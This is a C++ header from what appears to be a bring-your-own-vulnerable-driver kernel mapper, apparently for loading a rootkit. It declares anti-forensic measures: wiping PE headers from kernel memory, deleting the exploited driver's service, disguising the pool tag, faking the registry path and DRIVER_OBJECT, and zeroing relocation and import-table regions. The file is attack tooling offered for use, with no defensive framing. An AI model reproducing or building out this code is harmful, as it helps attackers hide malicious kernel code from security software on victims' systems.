#pragma once
// stealth.hpp — Six independently-switchable stealth measures for the manual mapper.
//
// Usage:
//   StealthConfig cfg = StealthConfig::from_string("headers,free,tag,regpath");
//   uint32_t tag = cfg.alloc_tag();                   // pre-entry: use in alloc_kernel()
//   std::wstring rp = stealth_make_regpath(cfg);      // pre-entry: pass to entry as RDX
//   stealth_post_entry(prim, kbase, image_size,       // post-entry: cleanup in correct order
//                      headers_size, reloc_va, reloc_size,
//                      L"byovd_rtk", cfg);
//
// Order contract (must be respected by callers):
//   1. apply_relocs / resolve_imports / init_security_cookie  (pe_map.cpp)
//   2. DriverEntry( fake_driver_obj, fake_reg_path )           (invoke_entry)
//   3. stealth_post_entry() — first CLEANUP, then HEADERS, then FREE

#include <windows.h>
#include <cstdint>
#include <string>
#include <vector>

namespace byovd {

class IPrimitive;

// ----------------------------------------------------------------
// Six stealth measures
// ----------------------------------------------------------------
enum class StealthFlags : uint32_t {
    NONE      = 0,
    HEADERS   = 1 << 0,  // null MZ/PE/section-table prefix at kbase after entry
    FREE      = 1 << 1,  // stop + delete primitive driver service
    TAG       = 1 << 2,  // replace 'BYVd' pool tag with a benign Windows-like tag
    REGPATH   = 1 << 3,  // pass a fake DriverRegistryPath to entry
    DRIVEROBJ = 1 << 4,  // allocate + init a minimal fake DRIVER_OBJECT for entry
    CLEANUP   = 1 << 5,  // zero .reloc and IAT regions in pool after entry
    ALL       = 0x3F,
};

inline StealthFlags operator|(StealthFlags a, StealthFlags b) {
    return static_cast<StealthFlags>(static_cast<uint32_t>(a) | static_cast<uint32_t>(b));
}
inline bool has_flag(StealthFlags set, StealthFlags f) {
    return (static_cast<uint32_t>(set) & static_cast<uint32_t>(f)) != 0;
}

struct StealthConfig {
    StealthFlags flags = StealthFlags::NONE;

    bool is_set(StealthFlags f) const { return has_flag(flags, f); }

    // Parse comma-separated list: "headers,free,tag,regpath,driverobj,cleanup" or "all"/"none"
    static StealthConfig from_string(const char* s);

    // Returns a benign-looking pool tag when TAG is set, otherwise DEFAULT_TAG ('BYVd').
    uint32_t alloc_tag() const;
};

// Pre-entry: build a fake DriverRegistryPath.
// Returns an empty string when REGPATH is not set (caller uses its own path).
std::wstring stealth_make_regpath(const StealthConfig& cfg);

// Pre-entry: allocate + init a minimal fake DRIVER_OBJECT in kernel pool.
// Returns kernel VA of the allocated DRIVER_OBJECT on success, 0 on failure or if
// DRIVEROBJ is not set.
uint64_t stealth_alloc_driver_object(IPrimitive& prim, const StealthConfig& cfg);

// Post-entry: perform all selected cleanup measures in safe order:
//   CLEANUP  — zero reloc_va..reloc_va+reloc_size and iat_va..iat_va+iat_size
//   HEADERS  — zero kbase..kbase+headers_size
//   FREE     — stop + delete primitive SCM service named svc_name
// (DRIVEROBJ cleanup: caller calls free_kernel on the returned VA)
void stealth_post_entry(IPrimitive& prim,
                        uint64_t kbase,
                        uint32_t headers_size,
                        uint64_t reloc_kva,   uint32_t reloc_size,
                        uint64_t iat_kva,     uint32_t iat_size,
                        const wchar_t*  svc_name,
                        const StealthConfig& cfg);

} // namespace byovd
